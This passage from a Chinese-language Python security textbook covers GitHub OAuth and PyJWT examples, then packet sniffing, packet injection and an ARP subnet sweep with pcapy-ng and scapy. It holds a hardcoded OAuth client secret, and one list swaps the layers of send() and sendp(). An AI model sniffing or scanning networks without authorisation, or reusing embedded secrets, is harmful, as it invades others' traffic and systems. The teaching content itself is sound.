图 4.5：在 GitHub 服务中生成新的客户端密钥

接下来，我们实现一个脚本，其目标是向 GitHub 服务请求一个令牌，该令牌授权用户访问其在 GitHub 服务上的个人资料信息。你可以在 requests_oauth 文件夹中的 github_oauth.py 文件中找到以下代码：

```python
from requests_oauthlib import OAuth2Session
import json
client_id = "f97ae0269c79de5bb177"
client_secret = "53488c4d18ab6f462dc2d119a1673120259e1f0b"
authorization_base_url = 'https://github.com/login/oauth/authorize'
token_url = 'https://github.com/login/oauth/access_token'
github = OAuth2Session(client_id)
authorization_url, state = github.authorization_url(authorization_base_url)
print('Please go here and authorize,', authorization_url)
redirect_response = input('Paste the full redirect URL here:')
github.fetch_token(token_url, client_secret=client_secret, authorization_response=redirect_response)
response = github.get('https://api.github.com/user')
print(response.content.decode())
dict_response = json.loads(response.content.decode())
for key,value in dict_response.items():
    print(key,"-->",value)
```

在前面的代码中，我们定义了在 GitHub 服务中生成的 client_id 和 client_secret。读者可以使用此服务生成自己的 client_id 和 client_secrets 密钥，并在前面代码中定义的变量中替换它们。

接下来，我们定义 GitHub API 文档中给出的 OAuth 端点。我们继续将用户重定向到 GitHub 进行授权，并从回调 URL 获取授权验证代码。使用 fetch_token() 方法，我们获取访问令牌；使用 get() 方法，我们获取受保护的资源，例如从授权用户访问用户个人资料。

执行前面的代码时，我们看到它如何生成一个使用 client_id 的 URL，我们必须使用它来授权应用程序。加载此 URL 时，它会执行从 token_url 和 client_secret 的授权重定向。

```
$ python github_oauth.py
Please go here and authorize, https://github.com/login/oauth/authorize?response_type=code&client_id=f97ae0269c79de5bb177&state=0g4jU0IXoKSJqdiMAymTtgDhPk5a1a
Paste the full redirect URL here: https://www.python.org/?code=0bb064b32d3926a23d88&state=0g4jU0IXoKSJqdiMAymTtgDhPk5a1a
{"login":"jmortega","id":4352324,"node_id":"MDQ6VXNlcjQzNTIzMjQ=","avatar_url":"https://avatars.githubusercontent.com/u/4352324?v=4","gravatar_id":"","url":"https://api.github.com/users/jmortega","html_url":"https://github.com/jmortega","followers_url":"https://api.github.com/users/jmortega/followers","following_url":"https://api.github.com/users/jmortega/following{/other_user}","gists_url":"https://api.github.com/users/jmortega/gists{/gist_id}","starred_url":"https://api.github.com/users/jmortega/starred{/owner}{/repo}","subscriptions_url":"https://api.github.com/users/jmortega/subscriptions","organizations_url":"https://api.github.com/users/jmortega/orgs","repos_url":"https://api.github.com/users/jmortega/repos","events_url":"https://api.github.com/users/jmortega/events{/privacy}","received_events_url":"https://api.github.com/users/jmortega/received_events","type":"User","site_admin":false,"name":"José Manuel Ortega","company":"http://jmortega.github.io/","blog":"https://www.amazon.co.uk/Jos%C3%A9-Manuel-Ortega/e/B07JH38HXD/","location":"UK","email":null,"hireable":true,"bio":"I am Software Engineer with focus on new technologies, open source, security and testing.Specialized in Python,Java,Docker and security testing projects","twitter_username":null,"public_repos":130,"public_
```

## 在Python中实现JSON Web Token（JWT）

JSON Web Token是一种在RFC 7519中标准化的访问令牌，它使得两方之间能够安全地交换数据。该令牌包含了关于一个实体的所有重要信息，这意味着无需查询数据库或在服务器上保存会话。与传统的cookie认证和授权方法相比，JSON Web Token提供了多项优势，因此它被用于以下场景：

- **REST应用程序：** 在REST应用程序中，JWT通过直接随请求发送认证数据来保证无状态性。
- **跨源资源共享：** JWT使用跨源资源共享来发送信息，这使其相对于通常不使用此过程发送的cookie具有巨大优势。
- **多框架使用：** 当使用多个框架时，认证数据可以更轻松地共享。

## JSON Web Token是如何工作的？

用户登录很好地说明了JSON Web Token的作用。在使用JWT之前，必须建立一个密钥。一旦用户成功输入其凭证，JWT就会随密钥一起返回并保存在本地。传输必须通过HTTPS进行，以便更好地保护数据。

这样，每次用户访问受保护的资源（如API或受保护的路由）时，用户代理会将JWT作为参数（例如，GET请求的jwt）或作为授权头（用于POST、PUT、OPTIONS和DELETE）发送。对方可以解密JWT，并在验证成功后执行请求。一个签名的JWT由三部分组成，全部经过Base64编码并用句点分隔：HEADER.PAYLOAD.SIGNATURE：

1. **头部（Header）：** 头部由两个值组成，提供有关令牌的重要信息，例如令牌类型以及使用的签名和/或加密算法。这可能是一个JWT头部的示例：{ "alg": "HS256", "type": "JWT" }

2. **载荷（Payload）：** 这由要编码的实际JSON对象组成。JSON Web Token的载荷字段包含将传递给应用程序的信息。这里定义了一些标准来确定传输哪些数据。信息以键/值对的形式提供，其中键在JWT中被称为声明（claims）。

3. **签名（Signature）：** 这使用双方共享的密钥来验证消息在传输过程中未被更改。JSON Web Token的签名是使用头部和载荷的Base64编码以及指定的签名或加密方法创建的。其结构由**JSON Web Signature（JWS）**定义，这是在RFC 7515中建立的标准。为了使签名有效，必须使用只有原始应用程序知道的密钥。一方面，签名验证消息未被修改；另一方面，如果令牌是用私钥签名的，它还保证JWT的发送者是正确的。

## 使用PyJWT

PyJWT是一个Python库，允许我们使用JWT标准对数据进行编码和解码。你可以在以下URL找到完整文档：

https://pyjwt.readthedocs.io/en/latest/installation.html

由于该模块在Python仓库中，可以使用以下命令进行安装：

```
$ pip install pyjwt
```

该模块提供`encode()`和`decode()`函数，它们提供了报告哈希算法的可能性，其默认值为HS256。在以下说明中，我们使用这些方法从数据生成令牌以及从令牌获取原始数据的过程。

```
>>> import jwt
>>> data={"data":"my_data"}
>>> token512 = jwt.encode(data, 'secret_key', algorithm='HS512')
>>> token512
'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoibXlfZGF0YSJ9.JWpuy1lXYzy6jRUfjgc6DMlaJxSAQVLKlf8mhC1aXPW-5tmo44eMg8IKE4iqweiUoBEJptnovjY3bXew0Z9oqg'
>>> output = jwt.decode(token512, 'secret_key', algorithms='HS512')
>>> output
{'data': 'my_data'}
```

在两个函数中使用相同的`secret_key`是一个基本要求，这样算法才能返回原始数据。如果`secret_key`与原始密钥不同，它会返回一条错误消息，表明**签名验证失败**。

```
>>> output = jwt.decode(token512, 'other_secret_key', algorithms='HS512')
Traceback (most recent call last):
  raise InvalidSignatureError("Signature verification failed")
jwt.exceptions.InvalidSignatureError: Signature verification failed
```

在下面的示例中，我们看到如何对编码为JSON的对象进行编码和解码。为了编码此对象，我们使用`encode()`方法，它接收载荷、我们配置的密钥和算法作为参数。对于解码过程，使用`decode()`方法，其参数是编码过程中获得的令牌、密钥和算法。你可以在pyjwt文件夹内的pyjwt_encode_decode.py文件中找到以下代码：

```
import datetime
import jwt
SECRET_KEY = "python_jwt"
json_data = {
    "sender": "Python JWT",
    "message": "Testing Python JWT",
    "date": str(datetime.datetime.now()),
}
encoded_token = jwt.encode(payload=json_data, key=SECRET_KEY,
algorithm="HS256")
print("Token:",encoded_token)
try:
    decode_data = jwt.decode(jwt=encoded_token, key=SECRET_KEY,
algorithms="HS256")
    print("Decoded data:",decode_data)
except Exception as e:
    message = f"Token is invalid --> {e}"
    print({"message": message})
```

执行前面的脚本时，我们看到如何从JSON格式编码的数据中获取令牌。之后，我们应用解码以从令牌和密钥获取原始数据。

```
$ python pyjwt_encode_decode.py
Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.
eyJzZW5kZXIiOiJQeXRob24gSldUIiwibWVzc2FnZSI6IlRlc3RpbmcgUHl0aG9uIEpXVCIs
ImRhdGUiOiIyMDIyLTExLTIxIDIzOjM3OjUwLjEyMjgxMCJ9.ckpJagYc-wJo7rhHr_AQgtKE-
u4RkEXuAXq1okdKchs
Decoded data: {'sender': 'Python JWT', 'message': 'Testing Python JWT',
'date': '2022-11-21 23:37:50.122810'}
```

在前面的脚本中，我们使用相同的密钥来解码使用HS256算法生成的令牌。如果你想使此令牌失效，可以添加另一个名为`exp`的字段，其过期时间设置为早于执行日期的日期。

```
json_data = {
    "sender": "Python JWT",
    "message": "Testing Python JWT",
    "date": str(datetime.datetime.now()),
    "exp": datetime.datetime.utcnow() - datetime.timedelta(seconds=1)
}
```

如果令牌有效，那么我们将获得正确的JSON对象；否则，Python解释器会抛出一个异常，说明**令牌无效**。

```
Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.
eyJzZW5kZXIiOiJQeXRob24gSldUIiwibWVzc2FnZSI6IlRlc3RpbmcgUHl0aG9uIEpXVCIs
ImRhdGUiOiIyMDIyLTExLTIxIDIzOjM3OjUwLjEyMjgxMCJ9.5Qvp05cr2IcFeJqAmF2-Wcr69Pd55LMIVZzfS7O58fs
{'message': 'Token is invalid --> Signature has expired'}
```

## 总结

在本章中，我们研究了用于构建HTTP客户端和实现认证的urllib.request、requests、requests-oauthlib和pyjwt模块。如果我们想从Python应用程序中使用API端点，requests模块是一个非常有用的工具。在最后一节中，我们回顾了主要的认证机制以及如何使用requests模块实现它们。

在下一章中，我们将探索Python中的网络编程包，使用pcapy和scapy模块分析网络流量。

## 问题

作为总结，这里有一系列问题供你测试关于本章材料的知识。你可以在*附录*的*评估*部分找到答案：

1. 我们如何通过requests和urllib模块传递一个字典类型的数据结构到请求体中来实现POST请求？
2. 我们如何使用requests模块访问请求和响应头？
3. 在授权过程中，提供OAuth 2.0协议的主要角色有哪些？
4. 哪种机制通过使用单向哈希加密算法来改进基本认证过程？
5. 哪个头部用于标识我们用来向URL发送请求的浏览器和操作系统？

## 延伸阅读

在以下链接中，你可以找到更多关于我们提到的工具和一些模块的官方Python文档的信息：

- urllib.request文档：https://docs.python.org/3/library/urllib.request.html
- requests文档：https://requests.readthedocs.io
- requests-oauthlib文档：https://requests-oauthlib.readthedocs.io
- pyjwt文档：https://pyjwt.readthedocs.io

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_178_0.png)

## 5 分析网络流量与数据包嗅探

本章将向你介绍使用Python中的**pcapy-ng**和**scapy**模块分析网络流量的一些基础知识。这些模块使你能够编写能够理解网络流量的小型Python脚本。Scapy是一个用Python编写的网络数据包操作工具，它可以伪造或解码数据包、转发数据包、捕获数据包以及匹配请求和响应。

本章将涵盖以下主题：

-   理解pcapy-ng模块，用于在网络上捕获和注入数据包。
-   探索scapy模块，用于捕获、分析、操作和注入网络数据包。
-   实现scapy模块进行网络端口扫描。
-   使用scapy模块读取pcap文件。
-   理解scapy模块进行数据包嗅探。
-   使用scapy检测ARP欺骗攻击。

## 技术要求

为了充分利用本章内容，你需要在本地计算机上安装Python发行版，并具备一些关于数据包、捕获以及使用Wireshark等工具嗅探网络的基础知识。同时建议使用Unix发行版，以便于安装和使用scapy模块。我们将使用Python 3.10版本，可从 https://www.python.org/downloads 下载。

本章的示例和源代码可在GitHub仓库 https://github.com/PacktPublishing/Python-for-Security-and-Networking 中获取。

查看以下视频以了解代码的实际运行效果：https://packt.link/Chapter05。

## 使用pcapy-ng捕获和注入数据包

在本节中，你将学习pcapy-ng的基础知识，以及如何捕获和读取数据包头。pcapy-ng是一个Python模块，它使Python脚本能够在网络上捕获数据包，并且在与其他用于构建和处理数据包的Python类集合结合使用时非常高效。你可以在 https://github.com/stamparm/pcapy-ng 下载源代码以及最新的稳定版和开发版。

要在你的操作系统上安装pcapy-ng，可以使用以下命令：

```
$ pip install pcapy-ng
Collecting pcapy-ng
  Downloading pcapy-ng-1.0.9.tar.gz (38 kB)
Building wheels for collected packages: pcapy-ng
  Building wheel for pcapy-ng (setup.py) ... done
  Created wheel for pcapy-ng: filename=pcapy_ng-1.0.9-cp310-cp310-linux_x86_64.whl size=79955
  sha256=3b2e321d2bc02106c1d3899663f9d5138bb523397c246274501cdc1c74f639e9
  Stored in directory: /root/.cache/pip/wheels/27/de/8d/474edb046464fd3c3bf2a79dec3222b732b5410d2e0097d2b0
Successfully built pcapy-ng
Installing collected packages: pcapy-ng
Successfully installed pcapy-ng-1.0.9
```

### 使用pcapy-ng捕获数据包

pcapy-ng模块提供了`open_live()`函数，用于从特定接口捕获数据包，我们可以指定每次捕获的字节数以及其他参数，如混杂模式和超时。在下面的示例中，我们使用`findalldevs()`方法获取你机器的所有接口，并使用选定的接口获取捕获的字节数。你可以在pcapy文件夹内的`pcapy_capturing_packets.py`文件中找到以下代码：

```
import pcapy
import datetime
interfaces = pcapy.findalldevs()
print("Available interfaces are :")
for interface in interfaces:
    print(interface)
interface = input("Enter interface name to sniff : ")
print("Sniffing interface " + interface)
cap = pcapy.open_live(interface, 65536 , 1 , 0)
while True:
    (header, payload) = cap.next()
    print ('%s: captured %d bytes' %(datetime.datetime.now(), header.getlen()))
```

你可以从前面的列表中选择一个感兴趣的网络接口。再次调用脚本，这次使用sudo权限，我们将实时看到在该接口上捕获的字节数：

```
$ sudo python pcapy_capturing_packets.py
Available interfaces are:
wlo1
any
lo
....
Enter interface name to sniff: wlo1
Sniffing interface wlo1
2022-12-03 17:39:09.033355: captured 412 bytes
2022-12-03 17:39:09.033435: captured 432 bytes
2022-12-03 17:39:09.033492: captured 131 bytes
...
```

> 请注意，我们通常需要使用sudo执行命令，因为访问接口需要系统管理员权限。

### 从数据包中读取头部信息

在下面的示例中，我们从特定设备（wlo1）捕获数据包，并为每个数据包获取头部和负载，以提取有关MAC地址、IP头和协议的信息。你可以在pcapy文件夹内的`pcapy_reading_headers.py`文件中找到以下代码：

```
import pcapy
from struct import *
interfaces = pcapy.findalldevs()
print("Available interfaces are :")
for interface in interfaces:
    print(interface)
interface = input("Enter interface name to sniff : ")
cap = pcapy.open_live(interface, 65536, 1, 0)
while True:
    (header,payload) = cap.next()
    l2hdr = payload[:14]
    l2data = unpack("!6s6sH", l2hdr)
    srcmac = "%.2x:%.2x:%.2x:%.2x:%.2x:%.2x" % (l2hdr[0], l2hdr[1],
    l2hdr[2], l2hdr[3], l2hdr[4], l2hdr[5])
    dstmac = "%.2x:%.2x:%.2x:%.2x:%.2x:%.2x" % (l2hdr[6], l2hdr[7],
    l2hdr[8], l2hdr[9], l2hdr[10],l2hdr[11])
    print("Source MAC: ", srcmac, " Destination MAC: ", dstmac)
    # get IP header from bytes 14 to 34 in payload
    ipheader = unpack('!BBHHHBBH4s4s' , payload[14:34])
    timetolive = ipheader[5]
    protocol = ipheader[6]
    print("Protocol ", str(protocol), " Time To Live: ", str(timetolive))
```

```
$ sudo python pcapy_reading_headers.py
Available interfaces are :
wlo1
any
lo
enp0s25
docker0
br-9ab711bca770
bluetooth0
bluetooth-monitor
nflog
nfqueue
dbus-system
dbus-session
Enter interface name to sniff :wlo1
Source MAC:  a4:4e:31:d8:c2:80  Destination MAC:  f4:1d:6b:dd:14:d0
Protocol  6  Time To Live:  234
Source MAC:  f4:1d:6b:dd:14:d0  Destination MAC:  a4:4e:31:d8:c2:80
Protocol  6  Time To Live:  64
.....
```

执行前面的脚本时，它会返回每个捕获数据包的MAC地址和生存时间。

### 使用pcapy-ng读取pcap文件

在数据包捕获过程中，经常会遇到扩展名为`.pcap`的文件。该文件包含帧和网络数据包，如果我们需要保存网络分析的结果以供后续处理，它非常有用。存储在`.pcap`文件中的信息可以按需分析多次，而不会改变原始文件。

通过`open_offline()`函数，我们可以读取pcap文件并获取一个可以直接从Python处理的数据包列表。你可以在pcapy文件夹内的`pcapy_read_pcap.py`文件中找到以下代码：

```
import pcapy
from struct import *
pcap_file = pcapy.open_offline("packets.pcap")
count = 1
while count<500:
    print("Packet #: ", count)
    count = count + 1
    (header,payload) = pcap_file.next()
    l2hdr = payload[:14]
    l2data = unpack("!6s6sH", l2hdr)
    srcmac = "%.2x:%.2x:%.2x:%.2x:%.2x:%.2x" % (l2hdr[0], l2hdr[1],
    l2hdr[2], l2hdr[3], l2hdr[4], l2hdr[5])
    dstmac = "%.2x:%.2x:%.2x:%.2x:%.2x:%.2x" % (l2hdr[6], l2hdr[7],
    l2hdr[8], l2hdr[9], l2hdr[10],l2hdr[11])
    print("Source MAC: ", srcmac, " Destination MAC: ", dstmac)
    ipheader = unpack('!BBHHHBBH4s4s' , payload[14:34])
    timetolive = ipheader[5]
    protocol = ipheader[6]
    print("Protocol ", str(protocol), " Time To Live: ", str(timetolive))
    count = count + 1
```

在上面的代码中，我们读取了pcapy文件夹中包含的`packets.pcap`捕获文件的前500个数据包。对于每个数据包，我们获取源和目的MAC地址，以及协议和数据包的**生存时间（TTL）**。

## 使用scapy捕获和注入数据包

网络流量分析，即两个主机之间交换的、可被拦截的数据包，可以帮助我们在了解参与通信的系统细节时识别出详细信息。消息和通信持续时间是监听网络介质的攻击者可以获取的一些有价值的信息。

### scapy简介

Scapy是一个用Python编写的模块，用于操作数据包，支持多种网络协议。它允许创建和修改各种类型的网络数据包，实现了被动捕获和嗅探数据包的功能，然后对这些数据包执行操作。我建议在Linux系统上使用scapy，因为它是为Linux设计的。

最新版本的scapy确实支持Windows，但出于本章的目的，我假设你使用的是一个具有完整scapy安装功能的Linux发行版。要安装scapy，你可以按照 https://scapy.net 上的说明操作，并执行以下命令：

```
$ sudo pip install scapy
Collecting scapy
  Downloading scapy-2.4.5.tar.gz (1.1 MB)
     |████████████████████████████| 1.1 MB 4.6 MB/s
Building wheels for collected packages: scapy
  Building wheel for scapy (setup.py) ... done
  Created wheel for scapy: filename=scapy-2.4.5-py2.py3-none-any.whl size=1261554 sha256=15d3e4d36f73cdf2fd319ee17047d49cba49ae0a14e7ad90556784247f220f84
  Stored in directory: /root/.cache/pip/wheels/85/7a/e6/48f944c02302d8d0252c148bdab7616a1567737c1e57117c31
Successfully built scapy
Installing collected packages: scapy
Successfully installed scapy-2.4.5
```

当你在操作系统上安装 scapy 后，可以通过以下方式访问其**命令行界面 (CLI)**：

```
$ scapy
```

![](img/94718076aff7986b25e38f5571b77c9e_185_0.png)

*图 5.1：访问 scapy CLI*

## Scapy 命令

Scapy 提供了许多命令来探测网络。我们可以用两种方式使用 scapy：在终端窗口中交互式使用，或者通过将其作为库导入，从 Python 脚本中编程使用。我们可以用来获取 scapy 中可用层和函数的主要功能有：

- **ls()**：列出可用的层。
- **explore()**：用于可视化现有层的图形界面。
- **lsc()**：列出可用函数。
- **send()**：向第 2 层发送数据包。
- **sendp()**：向第 3 层发送数据包。
- **sr()**：在第 3 层发送并接收数据包。
- **srp()**：在第 2 层发送并接收数据包。
- **sr1()**：在第 3 层发送并仅接收第一个数据包。
- **srp1()**：在第 2 层发送并仅接收第一个数据包。
- **sniff()**：数据包嗅探。
- **traceroute()**：路由追踪命令。
- **arping()**：发送 'who-has' ARP 请求以确定网络上哪些主机处于活动状态。

Scapy 支持超过 300 种网络协议。我们可以使用 ls() 命令获取 scapy 支持的协议列表：

```
>>> ls()
AH             : AH
AKMSuite       : AKM suite
ARP            : ARP
ASN1P_INTEGER  : None
ASN1P_OID      : None
ASN1P_PRIVSEQ  : None
ASN1_Packet    : None
ATT_Error_Response : Error Response
ATT_Exchange_MTU_Request : Exchange MTU Request
ATT_Exchange_MTU_Response : Exchange MTU Response
ATT_Execute_Write_Request : Execute Write Request
ATT_Execute_Write_Response : Execute Write Response
ATT_Find_By_Type_Value_Request : Find By Type Value Request
......
```

通过前面的命令，我们可以看到某个层中可以发送的参数。在括号中，我们可以指定想要获取更多信息的层。下面展示了使用不同参数执行 ls() 命令的结果，我们可以看到 IP、ICMP 和 TCP 协议支持的字段：

```
>>> ls(IP)
version    : BitField  (4 bits)           = ('4')
ihl         : BitField  (4 bits)           = ('None')
tos         : XByteField                   = ('0')
len         : ShortField                    = ('None')
id          : ShortField                    = ('1')
flags       : FlagsField                    = ('<Flag 0 ()>')
frag        : BitField  (13 bits)          = ('0')
ttl         : ByteField                     = ('64')
proto       : ByteEnumField                 = ('0')
chksum     : XShortField                     = ('None')
src        : SourceIPField                   = ('None')
dst        : DestIPField                     = ('None')
options    : PacketListField                 = ('[]')
>>> ls(ICMP)
type       : ByteEnumField                   = ('8')
code       : MultiEnumField (Depends on 8)   = ('0')
chksum     : XShortField                     = ('None')
id         : XShortField (Cond)              = ('0')
seq        : XShortField (Cond)              = ('0')
ts_ori     : ICMPTimeStampField (Cond)       = ('70780296')
ts_rx      : ICMPTimeStampField (Cond)       = ('70780296')
ts_tx      : ICMPTimeStampField (Cond)       = ('70780296')
gw         : IPField (Cond)                  = ('0.0.0.0')
ptr        : ByteField (Cond)                = ('0')
reserved   : ByteField (Cond)                = ('0')
length     : ByteField (Cond)                = ('0')
addr_mask  : IPField (Cond)                  = ('0.0.0.0')
nexthopmtu : ShortField (Cond)               = ('0')
unused     : MultipleTypeField (ShortField, IntField, StrFixedLenField) = ("b''")

>>> ls(TCP)
sport      : ShortEnumField                  = ('20')
dport      : ShortEnumField                  = ('80')
seq        : IntField                        = ('0')
ack        : IntField                        = ('0')
dataofs    : BitField  (4 bits)              = ('None')
reserved   : BitField  (3 bits)              = ('0')
flags      : FlagsField                      = ('<Flag 2 (S)>')
window     : ShortField                      = ('8192')
chksum     : XShortField                     = ('None')
urgptr     : ShortField                      = ('0')
options    : TCPOptionsField                 = ("b''")
```

此外，你可以使用 lsc() 命令查看 scapy 中可用的函数：

```
>>> lsc()
IPID_count : Identify IP id values classes in a list of packets
arpcachepoison : Poison target's cache with (your MAC,victim's IP)
couple
arping : Send ARP who-has requests to determine which hosts
are up
arpleak : Exploit ARP leak flaws, like NetBSD-SA2017-002.
bind_layers : Bind 2 layers on some specific fields' values.
bridge_and_sniff : Forward traffic between interfaces if1 and if2,
sniff and return
chexdump : Build a per-byte hexadecimal representation
computeNIGroupAddr : Compute the NI group Address. Can take a FQDN as the
input parameter
```

Scapy 帮助我们在 TCP/IP 协议的任何层创建自定义数据包。数据包是通过从物理层（以太网）的最低层开始逐层创建的，直到达到应用层。在下图中，我们可以看到 scapy 按层管理的结构。

![](img/94718076aff7986b25e38f5571b77c9e_188_0.png)

在 scapy 中，一个层通常代表一个协议。网络协议以栈的形式组织，其中每一步由一个层或协议组成。一个网络数据包由多个层组成，每一层负责通信的一部分。

scapy 中的数据包是一组准备发送到网络的结构化数据。数据包必须遵循逻辑结构，这取决于你想要模拟的通信类型。这意味着如果你想发送一个 TCP/IP 数据包，你必须遵循 TCP/IP 标准中定义的协议规则。

默认情况下，IP 层被配置为本地主机地址 127.0.0.1 的目标 IP，该地址指向运行 scapy 的本地机器。我们可以从命令行运行 scapy 来检查我们的本地主机地址：

```
>>> ip =IP()
>>> ip.show()
###[ IP ]###
  version   = 4
  ihl         = None
  tos         = 0x0
  len         = None
  id          = 1
  flags       =
  frag        = 0
  ttl         = 64
  proto       = hopopt
  chksum      = None
  src         = 127.0.0.1
  dst         = 127.0.0.1
  options    = None
```

如果我们希望数据包发送到另一个 IP 或域名，我们将需要配置 IP 层。以下命令将创建一个包含 IP 和 ICMP 层的数据包：

```
>>> icmp_packet=IP(dst='www.python.org')/ICMP()
```

此外，我们还可以使用一些方法，如 show() 和 show2()，它们允许我们查看特定数据包的详细信息：

```
>>> icmp_packet.show()
###[ IP ]###
  version   = 4
  ihl       = None
  tos       = 0x0
  len       = None
  id        = 1
  flags     =
  frag      = 0
  ttl       = 64
  proto     = icmp
  chksum    = None
  src       = 192.168.18.21
  dst       = Net("www.python.org/32")
  options   = None
###[ ICMP ]###
    type      = echo-request
    code      = 0
    chksum    = None
    id        = 0x0
    seq       = 0x0
    unused    = ''
>>> icmp_packet.show2()
###[ IP ]###
  version  = 4
  ihl      = 5
  tos      = 0x0
  len      = 28
  id       = 1
  flags    =
  frag     = 0
  ttl      = 64
  proto    = icmp
  chksum   = 0x8bde
  src      = 192.168.18.21
  dst      = 151.101.132.223
  options  = None
###[ ICMP ]###
  type     = echo-request
  code     = 0
  chksum   = 0xf7ff
  id       = 0x0
  seq      = 0x0
  unused   = ''
```

通过以下命令，我们可以查看特定数据包的结构：

```
>>> ls(icmp_packet)
version    : BitField  (4 bits)            = 4              ('4')
ihl         : BitField  (4 bits)            = None
('None')
tos         : XByteField                    = 0              ('0')
len         : ShortField                    = None
('None')
id          : ShortField                    = 1              ('1')
```

## 使用 scapy 发送数据包

在 scapy 中发送数据包，我们有两种可用的方法：

- **send()**：在第 3 层处理数据包
- **sendp()**：在第 2 层处理数据包

如果我们需要控制第 3 层或 IP 层的数据包，可以使用 `send()` 来发送数据包。如果我们需要控制第 2 层（以太网）的数据包，则可以使用 `sendp()`。我们可以在 `scapy.sendrecv` 模块中对这两个函数使用 `help()` 方法来获取参数信息：

```
>>> help(send)
send(x, iface=None, **kargs)
    Send packets at layer 3
    :param x: the packets
    :param inter: time (in s) between two packets (default 0)
    :param loop: send packet indefinitely (default 0)
    :param count: number of packets to send (default None=1)
    :param verbose: verbose mode (default None=conf.verbose)
    :param realtime: check that a packet was sent before sending the next one
    :param return_packets: return the sent packets
    :param socket: the socket to use (default is conf.L3socket(kargs))
    :param iface: the interface to send the packets on
    :param monitor: (not on linux) send in monitor mode
    :returns: None
>>> help(sendp)
sendp(x, iface=None, iface_hint=None, socket=None, **kargs)
    Send packets at layer 2
```

使用 `send()` 方法，我们可以按如下方式发送一个特定的第 3 层数据包：

```
>>> send(packet)
```

要发送第 2 层数据包，我们可以使用 `sendp()` 方法。使用此方法时，我们需要添加一个以太网层并提供正确的接口来发送数据包：

```
>>> sendp(Ether()/IP(dst="packtpub.com")/ICMP()/"Layer 2 packet",iface="<interface>")
```

如前所述，这些方法提供了一些参数。例如，使用 `inter` 和 `loop` 选项，我们可以每隔 N 秒无限次地发送数据包：

```
>>> sendp(packet, loop=1, inter=1)
```

`sendp()` 和 `send()` 方法的工作方式类似；区别在于 `sendp()` 在第 2 层工作。这意味着不需要系统路由，信息将直接通过作为函数参数指定的网络适配器发送。

即使表面上没有通过任何系统路由进行通信，信息也会被发送。此函数还允许我们指定目标的 MAC 地址。如果我们指定了 MAC 地址，scapy 将尝试使用本地和远程地址自动解析它们。

在以下命令中，我们生成一个包含以太网、IP 和 ICMP 层的数据包。借助 Ether 层，我们可以获取此数据包的源和目标 MAC 地址：

```
>>> packet = Ether()/IP(dst="python.org")/ICMP()
>>> packet.show()
###[ Ethernet ]###
  dst       = f4:1d:6b:dd:14:d0
  src       = a4:4e:31:d8:c2:80
  type      = IPv4
```

我们也可以从 Python 脚本中执行这些操作。在下面的示例中，我们创建一个 ICMP 数据包发送到域名 python.org。你可以在 scapy 文件夹内的 `scapy_icmp_python.py` 文件中找到以下代码。

```
from scapy.all import *
packet=IP(dst='www.python.org')/ICMP()
packet.show()
sendp(packet)
```

`send()` 和 `sendp()` 方法允许我们将所需的信息发送到网络，但不允许我们接收响应。有许多方法可以接收我们生成的数据包的响应，但最有用的是使用 **sr** 系列方法（源自首字母缩写：**send and receive**）。用于发送和接收数据包的方法系列包括以下内容：

- **sr (...)**：向网络发送并接收一个数据包或一个数据包列表。它会等待，直到收到所有已发送数据包的响应。需要注意的是，此函数在第 3 层工作。换句话说，要了解如何发送数据包，请使用系统的路由。如果没有到所需目的地的路由，则无法发送数据包。
- **sr1 (...)**：其工作方式与 **sr (...)** 方法相同，不同之处在于它只捕获收到的第一个响应，并忽略任何其他响应。
- **srp (...)**：其工作方式与 **sr (...)** 方法相同，但在第 2 层工作。它允许我们通过特定接口发送信息。即使没有路由，信息也始终会被发送。
- **srp1 (...)**：其操作与 **sr1 (...)** 方法相同，但它在第 2 层工作。
- **srbt (...)**：通过蓝牙连接发送信息。
- **srloop (...)**：允许我们发送和接收信息 *N* 次。这意味着我们可以发送一个数据包三次，因此我们将按顺序收到三个数据包的响应。它还允许我们指定在收到数据包和未收到响应时要采取的操作。
- **srploop (...)**：与 srloop 相同，但在第 2 层工作。

如果我们想发送和接收数据包并有可能看到响应数据包，**sr1()** 方法会很有用。在下面的示例中，我们构建一个 ICMP 数据包并使用 **sr1()** 发送它：

```
>>> packet=IP(dst='www.python.org')/ICMP()
>>> sr1(packet)
Begin emission:
Finished sending 1 packets.
.*
Received 2 packets, got 1 answers, remaining 0 packets
<IP  version=4 ihl=5 tos=0x0 len=28 id=52517 flags= frag=0 ttl=59
proto=icmp chksum=0xc3b9 src=151.101.132.223 dst=192.168.18.21 |<ICMP
type=echo-reply code=0 chksum=0x0 id=0x0 seq=0x0 |>>
```

前面的数据包是对来自 Python 域的 TCP 连接的响应，我们可以看到它有两个层（IP 和 ICMP）。类似地，我们可以从 Python 脚本中使用 scapy。以下脚本允许我们连接到 Python 域，生成一个包含三层的数据包。

你可以在 scapy 文件夹内的 `scapy_send_receive.py` 文件中找到以下代码。

```
from scapy.all import *
packet=Ether()/IP(dst='www.python.org')/TCP(dport=80,flags="S")
packet.show()
srp1(packet, timeout=10)
```

`srp()` 方法与 Ether 和 ARP 层结合使用的另一个有趣用途是获取网段上的活动主机。例如，要扫描我们子网中的主机，只需执行 `srp()` 方法并显示活动主机的值即可：

```
>>> answer,unanswer = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/
ARP(pdst="192.168.18.0/24"),timeout=2)
Begin emission:
Finished sending 256 packets.
*.*............................................................
Received 70 packets, got 2 answers, remaining 254 packets
>>> answer.summary()
Ether / ARP who has 192.168.18.1 says 192.168.18.21 ==> Ether / ARP is at f4:1d:6b:dd:14:d0 says 192.168.18.1
Ether / ARP who has 192.168.18.44 says 192.168.18.21 ==> Ether / ARP is at e4:75:dc:b3:0e:ec says 192.168.18.44
```

另一个有趣的功能是能够执行 DNS 查询以获取域名服务器。在下面的示例中，我们构建一个包含 IP、UDP 和 DNS 层以及要查询的域名的数据包。然后，我们发送此数据包并获取响应数据包。你可以在 scapy 文件夹内的 `scapy_query_dns.py` 文件中找到以下代码：

```
from scapy.all import *
def queryDNS(dnsServer,dominio):
    packet_dns= IP(dst=dnsServer)/UDP(dport=53)/DNS(rd=1,qd=DNSQR(qname=dominio))
    response_packet = sr1(packet_dns,verbose=1)
    print(response_packet.show())
    return response_packet[DNS].summary()
```

if __name__ == "__main__":
    print(queryDNS("8.8.8.8", "www.python.org"))

